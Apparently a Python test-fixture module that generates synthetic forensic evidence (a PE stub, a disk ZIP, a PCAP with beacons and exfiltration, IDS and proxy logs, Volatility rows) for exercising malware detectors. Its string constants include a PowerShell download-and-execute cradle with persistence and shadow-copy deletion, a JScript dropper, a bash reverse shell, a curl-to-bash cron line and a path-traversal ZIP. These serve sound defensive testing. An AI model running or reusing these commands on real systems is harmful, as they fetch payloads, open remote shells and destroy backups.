"""Deterministic synthetic evidence fixtures used by the test suite.

Everything here is generated locally at test time (no network access, no
real malware). The EICAR string is the industry-standard *benign* antivirus
test pattern; the "malicious" scripts, PE and PCAP traffic are synthetic
strings/packets built purely to exercise the deterministic detectors.
"""

from __future__ import annotations

import io
import json
import struct
import zipfile
from datetime import datetime, timezone
from pathlib import Path
from typing import Dict, List, Optional, Sequence, Tuple

# Standard EICAR antivirus test file string (not malicious; used to verify
# static-analysis tooling responds to known test patterns).
EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"

MALICIOUS_DOMAIN = "cdn-update-service.top"
MALICIOUS_IP = "45.33.32.156"
BENIGN_IP = "93.184.216.34"
START_EPOCH = 1767225600.0  # 2026-01-01T00:00:00Z


def _iso(epoch: float) -> str:
    return datetime.fromtimestamp(epoch, tz=timezone.utc).isoformat(timespec="seconds")


# --------------------------------------------------------------------------- #
# Synthetic PE (valid enough for pefile; no imports, one .text section)
# --------------------------------------------------------------------------- #
def build_minimal_pe(extra_strings: Sequence[str] = ()) -> bytes:
    dos = bytearray(0x80)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 0x40)  # e_lfanew
    pe = bytearray(b"PE\x00\x00")
    # COFF file header: machine i386, 1 section, timestamp, no symbols, opt hdr 0xE0, executable|32bit
    pe += struct.pack("<HHIIIHH", 0x14C, 1, 0x60000000, 0, 0, 0xE0, 0x0102)
    opt = bytearray(0xE0)
    struct.pack_into("<H", opt, 0, 0x10B)      # PE32 magic
    struct.pack_into("<I", opt, 4, 0x200)      # SizeOfCode
    struct.pack_into("<I", opt, 16, 0x1000)    # AddressOfEntryPoint
    struct.pack_into("<I", opt, 20, 0x1000)    # BaseOfCode
    struct.pack_into("<I", opt, 24, 0x2000)    # BaseOfData
    struct.pack_into("<I", opt, 28, 0x400000)  # ImageBase
    struct.pack_into("<I", opt, 32, 0x1000)    # SectionAlignment
    struct.pack_into("<I", opt, 36, 0x200)     # FileAlignment
    struct.pack_into("<HHHHHH", opt, 40, 6, 0, 0, 0, 6, 0)  # OS/image/subsystem versions
    struct.pack_into("<I", opt, 56, 0x3000)    # SizeOfImage
    struct.pack_into("<I", opt, 60, 0x200)     # SizeOfHeaders
    struct.pack_into("<I", opt, 64, 0)         # CheckSum
    struct.pack_into("<H", opt, 68, 3)         # Subsystem: console
    struct.pack_into("<I", opt, 92, 16)        # NumberOfRvaAndSizes
    pe += opt
    payload = bytearray(b"\xcc" * 16)
    for s in extra_strings:
        payload += s.encode("ascii", "ignore") + b"\x00"
    payload += b"\xc3"
    raw = bytearray(0x200)
    raw[: len(payload)] = payload[:0x200]
    sec = struct.pack("<8sIIIIIIHHI", b".text\x00\x00\x00", len(payload), 0x1000, 0x200, 0x200,
                      0, 0, 0, 0, 0x60000020)
    image = bytes(dos) + bytes(pe) + sec
    image += b"\x00" * (0x200 - len(image))
    return image + bytes(raw)


# --------------------------------------------------------------------------- #
# Text artifacts
# --------------------------------------------------------------------------- #
PS_SCRIPT = r"""# Synthetic suspicious PowerShell sample used to exercise deterministic detectors
$ErrorActionPreference = 'SilentlyContinue'
$u = 'http://cdn-update-service.top/payload/stage2.ps1'
$wc = New-Object System.Net.WebClient
$data = $wc.DownloadString($u)
Invoke-Expression $data
$b64 = [Convert]::ToBase64String([Text.Encoding]::ASCII.GetBytes('whoami'))
powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand $b64
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v Updater /t REG_SZ /d "powershell -w hidden -enc $b64" /f
schtasks /create /tn UpdaterTask /tr "powershell -w hidden -enc $b64" /sc minute /mo 30 /f
vssadmin delete shadows /all /quiet
$c2 = 'http://cdn-update-service.top/gate.php'
# placeholder C2 address 45.33.32.156
"""

BAT_SCRIPT = r"""@echo off
powershell -w hidden -NoProfile -ExecutionPolicy Bypass -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA
schtasks /create /tn "SystemUpdate" /tr "cmd /c powershell -enc SQBFAFgA" /sc onlogon /f
copy %~f0 "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\updater.bat"
"""

JS_DROPPER = r"""// Synthetic WSH dropper (indicator exercise only)
var sh = new ActiveXObject("WScript.Shell");
var http = new ActiveXObject("MSXML2.XMLHTTP");
http.open("GET", "http://cdn-update-service.top/payload/stage2.exe", false);
http.send();
var ado = new ActiveXObject("ADODB.Stream");
ado.Write(http.responseBody);
ado.SaveToFile("C:\\Users\\Public\\stage2.exe");
sh.Run("C:\\Users\\Public\\stage2.exe");
"""

SH_REVERSE = """#!/bin/bash
# synthetic reverse shell indicator sample
bash -i >& /dev/tcp/45.33.32.156/4444 0>&1
"""

SCHEDULED_TASK_XML = """<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo><Description>Updater</Description></RegistrationInfo>
  <Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger></Triggers>
  <Principals><Principal id="Author"><RunLevel>HighestAvailable</RunLevel></Principal></Principals>
  <Settings><Hidden>true</Hidden></Settings>
  <Actions Context="Author">
    <Exec>
      <Command>powershell.exe</Command>
      <Arguments>-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand SQBFAFgA</Arguments>
    </Exec>
  </Actions>
</Task>
"""

DROPPER_PE_STRINGS = [
    "VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread",
    "cmd.exe /c powershell -enc SQBFAFgA", "http://cdn-update-service.top/gate.php",
    "CurrentVersion\\Run", "WinExec", "schtasks /create /tn Updater",
]


# --------------------------------------------------------------------------- #
# ZIP evidence fixture
# --------------------------------------------------------------------------- #
def disk_zip_members() -> List[Tuple[str, bytes]]:
    members: List[Tuple[str, bytes]] = [
        ("Users/alice/Downloads/invoice_update.ps1", PS_SCRIPT.encode("utf-8")),
        ("Users/alice/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/updater.bat", BAT_SCRIPT.encode("utf-8")),
        ("Users/bob/Desktop/eicar.com", EICAR),
        ("Users/bob/Downloads/run.js", JS_DROPPER.encode("utf-8")),
        ("Users/bob/Downloads/synthetic_dropper.exe", build_minimal_pe(DROPPER_PE_STRINGS)),
        ("Users/bob/Downloads/evil.sh", SH_REVERSE.encode("utf-8")),
        ("Users/carol/AppData/Local/Google/Chrome/User Data/Default/Login Data",
         b"SYNTHETIC-PLACEHOLDER-NOT-A-REAL-CREDENTIAL-STORE\x00" * 4),
        ("Windows/System32/Tasks/UpdaterTask", SCHEDULED_TASK_XML.encode("utf-16")),
        ("etc/cron.d/updater", b"* * * * * root curl -s http://cdn-update-service.top/x.sh | bash\n"),
        ("Users/alice/Documents/report_final.txt", b"Quarterly report - benign content.\n"),
    ]
    return members


def build_disk_zip(extra_members: Sequence[Tuple[str, bytes]] = (), prefix: str = "") -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, data in list(disk_zip_members()) + list(extra_members):
            zi = zipfile.ZipInfo(prefix + name, date_time=(2026, 1, 1, 0, 0, 0))
            zi.external_attr = 0o644 << 16
            zi.compress_type = zipfile.ZIP_DEFLATED
            zf.writestr(zi, data)
    return buf.getvalue()


def build_traversal_zip() -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("../escape.txt", b"should never be written outside")
        zf.writestr("ok.txt", b"harmless")
    return buf.getvalue()


# --------------------------------------------------------------------------- #
# PCAP fixture (Scapy)
# --------------------------------------------------------------------------- #
class _PcapBuilder:
    def __init__(self, client_ip: str = "10.10.0.5", dns_ip: str = "10.10.0.1"):
        self.pkts: List[object] = []
        self.client_ip = client_ip
        self.dns_ip = dns_ip
        self.cmac = "02:00:00:00:00:01"
        self.smac = "02:00:00:00:00:02"

    @staticmethod
    def _layers():
        from scapy.layers.dns import DNS, DNSQR, DNSRR
        from scapy.layers.inet import IP, TCP, UDP
        from scapy.layers.l2 import Ether
        from scapy.packet import Raw
        return Ether, IP, TCP, UDP, DNS, DNSQR, DNSRR, Raw

    def _add(self, pkt, ts: float) -> None:
        pkt.time = ts
        self.pkts.append(pkt)

    def dns(self, ts: float, qname: str, answer_ip: Optional[str] = None) -> None:
        Ether, IP, TCP, UDP, DNS, DNSQR, DNSRR, Raw = self._layers()
        q = Ether(src=self.cmac, dst=self.smac) / IP(src=self.client_ip, dst=self.dns_ip) / \
            UDP(sport=53111, dport=53) / DNS(id=0x1234, rd=1, qd=DNSQR(qname=qname))
        self._add(q, ts)
        if answer_ip:
            an = DNSRR(rrname=qname, type="A", ttl=300, rdata=answer_ip)
            r = Ether(src=self.smac, dst=self.cmac) / IP(src=self.dns_ip, dst=self.client_ip) / \
                UDP(sport=53, dport=53111) / DNS(id=0x1234, qr=1, rd=1, qd=DNSQR(qname=qname), an=an)
            self._add(r, ts + 0.02)

    def _tcp_pkt(self, ts, src_ip, dst_ip, sport, dport, flags, seq, ack, payload=b"", src_mac=None):
        Ether, IP, TCP, UDP, DNS, DNSQR, DNSRR, Raw = self._layers()
        p = Ether(src=src_mac or self.cmac, dst=self.smac) / IP(src=src_ip, dst=dst_ip) / \
            TCP(sport=sport, dport=dport, flags=flags, seq=seq, ack=ack, window=64240)
        if payload:
            p = p / Raw(load=payload)
        self._add(p, ts)

    def tcp_session(self, ts: float, dst_ip: str, dport: int, exchanges: Sequence[Tuple[str, bytes]],
                    sport: int = 51000, close: bool = True, step: float = 0.01) -> float:
        """Build a TCP session. ``exchanges`` = [("c", bytes) | ("s", bytes), ...]."""
        cseq, sseq = 1000, 5000
        t = ts
        cflags = "PA"
        # 3-way handshake
        self._tcp_pkt(t, self.client_ip, dst_ip, sport, dport, "S", cseq, 0)
        self._tcp_pkt(t + 0.001, dst_ip, self.client_ip, dport, sport, "SA", sseq, cseq + 1, src_mac=self.smac)
        cseq += 1
        sseq += 1
        self._tcp_pkt(t + 0.002, self.client_ip, dst_ip, sport, dport, "A", cseq, sseq)
        t += step
        for direction, payload in exchanges:
            if direction == "c":
                seg = 1400
                for i in range(0, len(payload), seg):
                    chunk = payload[i:i + seg]
                    self._tcp_pkt(t, self.client_ip, dst_ip, sport, dport, cflags, cseq, sseq, chunk)
                    cseq += len(chunk)
                    t += 0.0005
                self._tcp_pkt(t, dst_ip, self.client_ip, dport, sport, "A", sseq, cseq, src_mac=self.smac)
            else:
                seg = 1400
                for i in range(0, len(payload), seg):
                    chunk = payload[i:i + seg]
                    self._tcp_pkt(t, dst_ip, self.client_ip, dport, sport, cflags, sseq, cseq, chunk, src_mac=self.smac)
                    sseq += len(chunk)
                    t += 0.0005
                self._tcp_pkt(t, self.client_ip, dst_ip, sport, dport, "A", cseq, sseq)
            t += step
        if close:
            self._tcp_pkt(t, self.client_ip, dst_ip, sport, dport, "FA", cseq, sseq)
            self._tcp_pkt(t + 0.001, dst_ip, self.client_ip, dport, sport, "FA", sseq, cseq + 1, src_mac=self.smac)
            self._tcp_pkt(t + 0.002, self.client_ip, dst_ip, sport, dport, "A", cseq + 1, sseq + 1)
            t += step
        return t

    def write(self, path: Path) -> Path:
        from scapy.all import wrpcap
        wrpcap(str(path), self.pkts)
        return path


def build_attack_pcap(path: Path, include_exfil: bool = True, exfil_bytes: int = 5_500_000) -> Dict[str, object]:
    """Create a realistic synthetic attack capture; returns metadata about it."""
    b = _PcapBuilder()
    t = START_EPOCH
    # benign DNS + browsing noise
    b.dns(t, "update.microsoft.com", BENIGN_IP)
    b.tcp_session(t + 1, BENIGN_IP, 80, [
        ("c", b"GET / HTTP/1.1\r\nHost: update.microsoft.com\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n\r\n"),
        ("s", b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: 20\r\n\r\n<html>ok</html>xxxx"),
    ], sport=51001)
    # malicious DNS lookup
    b.dns(t + 10, MALICIOUS_DOMAIN, MALICIOUS_IP)
    # HTTP download of synthetic payload (published as malware candidate)
    pe = build_minimal_pe(DROPPER_PE_STRINGS)
    req = (f"GET /payload/stage2.exe HTTP/1.1\r\nHost: {MALICIOUS_DOMAIN}\r\n"
           "User-Agent: Microsoft BITS/7.8\r\nAccept: */*\r\nConnection: close\r\n\r\n").encode()
    resp = (f"HTTP/1.1 200 OK\r\nServer: nginx\r\nContent-Type: application/octet-stream\r\n"
            f"Content-Length: {len(pe)}\r\nConnection: close\r\n\r\n").encode() + pe
    b.tcp_session(t + 12, MALICIOUS_IP, 80, [("c", req), ("s", resp)], sport=51002)
    # periodic check-in beacons with jittered-but-regular interval to suspicious port 4444
    beacon_t = t + 30
    for i in range(7):
        body = f"id=WIN-0427&cmd=ping&seq={i}".encode()
        post = (f"POST /gate.php HTTP/1.1\r\nHost: {MALICIOUS_DOMAIN}\r\n"
                f"User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n"
                f"Content-Length: {len(body)}\r\nConnection: close\r\n\r\n").encode() + body
        b.tcp_session(beacon_t, MALICIOUS_IP, 4444, [("c", post), ("s", b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok")],
                      sport=52000 + i, step=0.02)
        beacon_t += 60 + (i % 3) * 1.5
    # large outbound upload (exfiltration volume heuristic)
    if include_exfil:
        hdr = (f"POST /upload HTTP/1.1\r\nHost: {MALICIOUS_DOMAIN}\r\n"
               f"Content-Type: application/octet-stream\r\nContent-Length: {exfil_bytes}\r\n\r\n").encode()
        pad = (b"CONFIDENTIAL-DATA-BLOCK-" * 3000)
        body = (pad * (exfil_bytes // len(pad) + 1))[:exfil_bytes]
        b.tcp_session(beacon_t + 120, BENIGN_IP, 8080, [("c", hdr + body), ("s", b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n")],
                      sport=52100, step=0.05)
    b.write(path)
    return {"path": str(path), "payload_sha256": __import__("hashlib").sha256(pe).hexdigest(),
            "beacon_count": 7, "beacon_interval_seconds": 60, "malicious_ip": MALICIOUS_IP,
            "malicious_domain": MALICIOUS_DOMAIN, "exfil_bytes": exfil_bytes if include_exfil else 0}


# --------------------------------------------------------------------------- #
# Log fixtures (Zeek TSV, Suricata EVE, NetFlow CSV, firewall KV, Squid)
# --------------------------------------------------------------------------- #
def build_zeek_files(out_dir: Path) -> List[Path]:
    out_dir.mkdir(parents=True, exist_ok=True)
    paths: List[Path] = []
    t0 = START_EPOCH + 40
    conn_fields = ["ts", "uid", "id.orig_h", "id.orig_p", "id.resp_h", "id.resp_p", "proto", "service",
                   "duration", "orig_bytes", "resp_bytes", "conn_state", "orig_pkts", "resp_pkts"]
    conn_rows = []
    for i in range(6):
        conn_rows.append("\t".join(str(x) for x in [
            f"{t0 + i * 60:.3f}", f"C{i}abc", "10.10.0.5", 52000 + i, MALICIOUS_IP, 4444, "tcp", "http",
            1.2, 340, 58, "SF", 6, 5,
        ]))
    conn = out_dir / "conn.log"
    conn.write_text(
        "#separator \\x09\n#set_separator\t,\n#empty_field\t(empty)\n#unlisted_field\t-\n"
        "#path\tconn\n#fields\t" + "\t".join(conn_fields) + "\n" + "\n".join(conn_rows) + "\n",
        encoding="utf-8")
    paths.append(conn)

    dns_fields = ["ts", "uid", "id.orig_h", "id.orig_p", "id.resp_h", "id.resp_p", "proto", "query",
                  "qclass_name", "qtype_name", "rcode_name", "answers"]
    dns_rows = "\n".join([
        f"{t0:.3f}\tD1\t10.10.0.5\t53111\t10.10.0.1\t53\tudp\t{MALICIOUS_DOMAIN}\tC_INTERNET\tA\tNOERROR\t{MALICIOUS_IP}",
        f"{t0 + 2:.3f}\tD2\t10.10.0.5\t53112\t10.10.0.1\t53\tudp\tupdate.microsoft.com\tC_INTERNET\tA\tNOERROR\t{BENIGN_IP}",
    ])
    dns = out_dir / "dns.log"
    dns.write_text("#separator \\x09\n#path\tdns\n#fields\t" + "\t".join(dns_fields) + "\n" + dns_rows + "\n",
                   encoding="utf-8")
    paths.append(dns)

    http_fields = ["ts", "uid", "id.orig_h", "id.orig_p", "id.resp_h", "id.resp_p", "method", "host", "uri",
                   "user_agent", "status_code", "request_body_len", "response_body_len", "resp_mime_types"]
    http_rows = "\n".join([
        f"{t0 + 5:.3f}\tC1\t10.10.0.5\t52001\t{MALICIOUS_IP}\t4444\tPOST\t{MALICIOUS_DOMAIN}\t/gate.php\t"
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\t200\t34\t2\ttext/html",
        f"{t0 + 9:.3f}\tC2\t10.10.0.5\t51002\t{MALICIOUS_IP}\t80\tGET\t{MALICIOUS_DOMAIN}\t/payload/stage2.exe\t"
        "Microsoft BITS/7.8\t200\t0\t1048\tapplication/octet-stream",
    ])
    http = out_dir / "http.log"
    http.write_text("#separator \\x09\n#path\thttp\n#fields\t" + "\t".join(http_fields) + "\n" + http_rows + "\n",
                    encoding="utf-8")
    paths.append(http)
    return paths


def build_suricata_eve(out_dir: Path) -> Path:
    out_dir.mkdir(parents=True, exist_ok=True)
    t0 = START_EPOCH + 60
    records = [
        {"timestamp": _iso(t0), "event_type": "alert", "src_ip": "10.10.0.5", "src_port": 52321,
         "dest_ip": MALICIOUS_IP, "dest_port": 4444, "proto": "TCP", "app_proto": "http",
         "alert": {"action": "allowed", "gid": 1, "signature_id": 2024897, "rev": 3,
                   "signature": "ET TROJAN Possible Generic C2 Beacon over HTTP (POST /gate.php)",
                   "category": "A Network Trojan was detected", "severity": 2}},
        {"timestamp": _iso(t0 + 1), "event_type": "alert", "src_ip": "10.10.0.5", "src_port": 52322,
         "dest_ip": MALICIOUS_IP, "dest_port": 80, "proto": "TCP", "app_proto": "http",
         "alert": {"action": "allowed", "gid": 1, "signature_id": 2027865, "rev": 1,
                   "signature": "ET POLICY Powershell Download Attempt", "category": "Potential Corporate Privacy Violation",
                   "severity": 1}},
        {"timestamp": _iso(t0 + 2), "event_type": "http", "src_ip": "10.10.0.5", "src_port": 52322,
         "dest_ip": MALICIOUS_IP, "dest_port": 80, "proto": "TCP",
         "http": {"hostname": MALICIOUS_DOMAIN, "url": "/stage3.ps1", "http_user_agent": "WindowsPowerShell/5.1",
                  "http_method": "GET", "status": 200, "http_content_type": "text/plain", "length": 120}},
        {"timestamp": _iso(t0 + 3), "event_type": "dns", "src_ip": "10.10.0.5", "dest_ip": "10.10.0.1",
         "proto": "UDP", "dns": {"type": "query", "rrname": MALICIOUS_DOMAIN, "rrtype": "A",
                                 "answers": [{"rdata": MALICIOUS_IP, "rrname": MALICIOUS_DOMAIN, "rrtype": "A"}]}},
        {"timestamp": _iso(t0 + 4), "event_type": "fileinfo", "src_ip": "10.10.0.5",
         "dest_ip": MALICIOUS_IP, "proto": "TCP",
         "fileinfo": {"sha256": "a" * 64, "md5": "b" * 32, "filename": "/payload/stage2.exe",
                      "magic": "PE32 executable", "size": 1048, "state": "CLOSED"}},
        {"timestamp": _iso(t0 + 5), "event_type": "flow", "src_ip": "10.10.0.5", "src_port": 52330,
         "dest_ip": MALICIOUS_IP, "dest_port": 4444, "proto": "TCP", "app_proto": "http",
         "flow": {"start": _iso(t0 + 5), "end": _iso(t0 + 7), "bytes_toserver": 800, "bytes_to_client": 100,
                  "pkts_toserver": 8, "pkts_to_client": 6, "state": "closed"}},
    ]
    eve = out_dir / "eve.json"
    eve.write_text("\n".join(json.dumps(r) for r in records) + "\n", encoding="utf-8")
    return eve


def build_netflow_csv(path: Path) -> Path:
    header = "Start Time,End Time,Src IP Addr,src port,Dest IP Addr,dest port,Protocol,Packets,Bytes,Flags"
    rows = [header]
    base = START_EPOCH + 300
    for i in range(8):
        rows.append(f"{_iso(base + 60 * i)},{_iso(base + 60 * i + 1)},10.10.0.5,53000,{MALICIOUS_IP},4444,TCP,10,700,SYN,ACK")
    rows.append(f"{_iso(base + 30)},{_iso(base + 35)},10.10.0.5,53010,{BENIGN_IP},443,TCP,40,12000,SYN,ACK")
    path.write_text("\n".join(rows) + "\n", encoding="utf-8")
    return path


def build_firewall_log(path: Path) -> Path:
    lines = []
    base = START_EPOCH + 400
    for i, (dport, action) in enumerate(((4444, "block"), (4444, "block"), (3389, "allow"), (8080, "block"), (22, "block"))):
        lines.append(f"ts={_iso(base + i)} src=10.10.0.5 dst={MALICIOUS_IP} proto=tcp spt={54000 + i} dpt={dport} "
                     f"action={action} bytes=1280 iface=eth0")
    path.write_text("\n".join(lines) + "\n", encoding="utf-8")
    return path


def build_squid_log(path: Path) -> Path:
    base = START_EPOCH + 500
    lines = [
        f"{base + 1:.3f} 12 10.10.0.5 TCP_MISS/200 1200 GET http://cdn-update-service.top/payload/stage2.exe - "
        "HIER_DIRECT/45.33.32.156 application/octet-stream",
        f"{base + 2:.3f} 5 10.10.0.5 TCP_MISS/200 34 POST http://cdn-update-service.top/gate.php - "
        "HIER_DIRECT/45.33.32.156 text/html",
    ]
    path.write_text("\n".join(lines) + "\n", encoding="utf-8")
    return path


def build_log_suite(out_dir: Path) -> Dict[str, object]:
    out_dir.mkdir(parents=True, exist_ok=True)
    zeek = build_zeek_files(out_dir)
    eve = build_suricata_eve(out_dir)
    nf = build_netflow_csv(out_dir / "netflow.csv")
    fw = build_firewall_log(out_dir / "firewall.log")
    sq = build_squid_log(out_dir / "proxy.log")
    return {"zeek": zeek, "eve": eve, "netflow": nf, "firewall": fw, "squid": sq}


# --------------------------------------------------------------------------- #
# Volatility plugin cache fixtures (for Memory Agent cache-path tests)
# --------------------------------------------------------------------------- #
def volatility_cache_rows() -> Dict[str, List[Dict[str, object]]]:
    """Synthetic Volatility 3 rows in the exact schema produced by the plugins."""
    t_created = _iso(START_EPOCH + 100)
    t_injected = _iso(START_EPOCH + 200)
    ev = _iso(START_EPOCH + 900)
    return {
        "windows.info": [
            {"Variable": "Kernel Base", "Value": "0xf80012340000"},
            {"Variable": "DTB", "Value": "0x1aa000"},
            {"Variable": "Symbols", "Value": "ntkrnlmp.pdb/abc123/ntkrnlmp.pdb"},
            {"Variable": "Is64Bit", "Value": True},
            {"Variable": "NTBuildLab", "Value": "19041.1.amd64fre.vb_release.191206-1406"},
        ],
        "windows.pslist": [
            {"PID": 4, "PPID": 0, "ImageFileName": "System", "Offset(V)": "0x800", "Threads": 100,
             "Handles": 0, "SessionId": 0, "Wow64": False, "CreateTime": t_created, "ExitTime": None},
            {"PID": 600, "PPID": 4, "ImageFileName": "smss.exe", "Offset(V)": "0x1000", "Threads": 2,
             "Handles": 30, "SessionId": 0, "Wow64": False, "CreateTime": t_created, "ExitTime": None},
            {"PID": 1200, "PPID": 600, "ImageFileName": "explorer.exe", "Offset(V)": "0x2000", "Threads": 40,
             "Handles": 500, "SessionId": 1, "Wow64": False, "CreateTime": t_created, "ExitTime": None},
            {"PID": 4000, "PPID": 1200, "ImageFileName": "powershell.exe", "Offset(V)": "0x3000", "Threads": 8,
             "Handles": 120, "SessionId": 1, "Wow64": False, "CreateTime": t_created, "ExitTime": None},
            {"PID": 4112, "PPID": 4000, "ImageFileName": "svchost.exe", "Offset(V)": "0x4000", "Threads": 4,
             "Handles": 80, "SessionId": 1, "Wow64": False, "CreateTime": t_created, "ExitTime": None},
        ],
        "windows.pstree": [
            {"PID": 4, "PPID": 0, "ImageFileName": "System", "Offset(V)": "0x800", "Threads": 100,
             "Handles": 0, "SessionId": 0, "Wow64": False, "CreateTime": t_created, "ExitTime": None,
             "Audit": "/", "Cmd": "", "Path": "", "__children": [
                 {"PID": 600, "PPID": 4, "ImageFileName": "smss.exe", "Offset(V)": "0x1000", "Threads": 2,
                  "Handles": 30, "SessionId": 0, "Wow64": False, "CreateTime": t_created, "ExitTime": None,
                  "Audit": "/", "Cmd": "", "Path": "\\SystemRoot\\System32\\smss.exe", "__children": []},
                 {"PID": 1200, "PPID": 600, "ImageFileName": "explorer.exe", "Offset(V)": "0x2000", "Threads": 40,
                  "Handles": 500, "SessionId": 1, "Wow64": False, "CreateTime": t_created, "ExitTime": None,
                  "Audit": "/", "Cmd": "C:\\Windows\\Explorer.EXE", "Path": "\\Device\\HarddiskVolume3\\Windows\\explorer.exe",
                  "__children": [
                      {"PID": 4000, "PPID": 1200, "ImageFileName": "powershell.exe", "Offset(V)": "0x3000",
                       "Threads": 8, "Handles": 120, "SessionId": 1, "Wow64": False, "CreateTime": t_created,
                       "ExitTime": None, "Audit": "/", "Cmd": "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgA",
                       "Path": "\\Device\\HarddiskVolume3\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                       "__children": [
                           {"PID": 4112, "PPID": 4000, "ImageFileName": "svchost.exe", "Offset(V)": "0x4000",
                            "Threads": 4, "Handles": 80, "SessionId": 1, "Wow64": False, "CreateTime": t_created,
                            "ExitTime": None, "Audit": "/", "Cmd": "\"C:\\Users\\alice\\AppData\\Local\\Temp\\svchost.exe\" -k netsvcs",
                            "Path": "\\Device\\HarddiskVolume3\\Users\\alice\\AppData\\Local\\Temp\\svchost.exe",
                            "__children": []},
                       ]},
                  ]},
             ]},
        ],
        "windows.psscan": [
            {"PID": 4, "PPID": 0, "ImageFileName": "System", "Offset(V)": "0x800", "Threads": 100, "Handles": 0,
             "SessionId": 0, "Wow64": False, "CreateTime": t_created, "ExitTime": None},
            {"PID": 1200, "PPID": 600, "ImageFileName": "explorer.exe", "Offset(V)": "0x2000", "Threads": 40,
             "Handles": 500, "SessionId": 1, "Wow64": False, "CreateTime": t_created, "ExitTime": None},
            {"PID": 4000, "PPID": 1200, "ImageFileName": "powershell.exe", "Offset(V)": "0x3000", "Threads": 8,
             "Handles": 120, "SessionId": 1, "Wow64": False, "CreateTime": t_created, "ExitTime": None},
            {"PID": 4112, "PPID": 4000, "ImageFileName": "svchost.exe", "Offset(V)": "0x4000", "Threads": 4,
             "Handles": 80, "SessionId": 1, "Wow64": False, "CreateTime": t_created, "ExitTime": None},
            {"PID": 5120, "PPID": 600, "ImageFileName": "evilhide.exe", "Offset(V)": "0x5000", "Threads": 2,
             "Handles": 12, "SessionId": 1, "Wow64": False, "CreateTime": t_injected, "ExitTime": None},
        ],
        "windows.cmdline": [
            {"PID": 4000, "Process": "powershell.exe",
             "Args": "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgA"},
            {"PID": 4112, "Process": "svchost.exe",
             "Args": "\"C:\\Users\\alice\\AppData\\Local\\Temp\\svchost.exe\" -k netsvcs"},
            {"PID": 1200, "Process": "explorer.exe", "Args": "C:\\Windows\\Explorer.EXE"},
        ],
        "windows.dlllist": [
            {"PID": 4000, "Process": "powershell.exe", "Base": "0x7ffb00000000", "Size": 12000, "Name": "kernel32.dll",
             "Path": "\\Device\\HarddiskVolume3\\Windows\\System32\\kernel32.dll", "LoadCount": 1, "LoadTime": t_created},
            {"PID": 4000, "Process": "powershell.exe", "Base": "0x7ffb10000000", "Size": 45000, "Name": "evil.dll",
             "Path": "\\Device\\HarddiskVolume3\\Users\\alice\\AppData\\Local\\Temp\\evil.dll", "LoadCount": 1,
             "LoadTime": t_injected},
        ],
        "windows.netscan": [
            {"Offset": "0x9000", "Proto": "TCPv4", "LocalAddr": "10.10.0.5", "LocalPort": 52000,
             "ForeignAddr": MALICIOUS_IP, "ForeignPort": 4444, "State": "ESTABLISHED", "PID": 4112,
             "Owner": "svchost.exe", "Created": t_injected},
            {"Offset": "0x9100", "Proto": "TCPv4", "LocalAddr": "10.10.0.5", "LocalPort": 445,
             "ForeignAddr": "0.0.0.0", "ForeignPort": 0, "State": "LISTENING", "PID": 4, "Owner": "System",
             "Created": None},
            {"Offset": "0x9200", "Proto": "UDPv4", "LocalAddr": "10.10.0.5", "LocalPort": 5353,
             "ForeignAddr": "*", "ForeignPort": 0, "State": "", "PID": 4112, "Owner": "svchost.exe",
             "Created": None},
        ],
        "windows.handles": [
            {"PID": 4000, "Process": "powershell.exe", "Offset": "0xa000", "HandleValue": "0x1a0",
             "Type": "Mutant", "GrantedAccess": "0x1f0001", "Name": "\\BaseNamedObjects\\SentinelTestMutex"},
            {"PID": 4112, "Process": "svchost.exe", "Offset": "0xa100", "HandleValue": "0x1b0",
             "Type": "File", "GrantedAccess": "0x12019f",
             "Name": "\\Device\\HarddiskVolume3\\Users\\alice\\AppData\\Local\\Temp\\evil.dll"},
        ],
        "windows.malfind": [
            {"PID": 4112, "Process": "svchost.exe", "Start VPN": "0x1f0000", "End VPN": "0x1f4000",
             "Protection": "PAGE_EXECUTE_READWRITE", "CommitCharge": 4, "PrivateMemory": 1, "File output": "",
             "Hexdump": "4d 5a 90 00 03 00 00 00", "Disasm": "0x1f0000: dec ebp"},
        ],
        "windows.filescan": [
            {"Offset": "0xb000", "Name": "\\Users\\alice\\AppData\\Local\\Temp\\evil.dll",
             "Size": 45000, "Cache": False},
            {"Offset": "0xb100", "Name": "\\Users\\alice\\Downloads\\invoice_update.ps1",
             "Size": 1200, "Cache": False},
            {"Offset": "0xb200", "Name": "\\Windows\\System32\\ntdll.dll", "Size": 2000000, "Cache": True},
        ],
    }


def write_volatility_cache(settings, evidence_sha256: str, version: str) -> Path:
    """Write cached Volatility JSON in the adapter's cache layout."""
    import hashlib
    sub = hashlib.sha256(evidence_sha256.encode()).hexdigest()[:16]
    cache_dir = settings.data_dir / "cache" / "volatility" / sub
    cache_dir.mkdir(parents=True, exist_ok=True)
    import re
    safe_ver = re.sub(r"[^A-Za-z0-9_.\-]", "_", version or "unknown")
    rows_by_plugin = volatility_cache_rows()
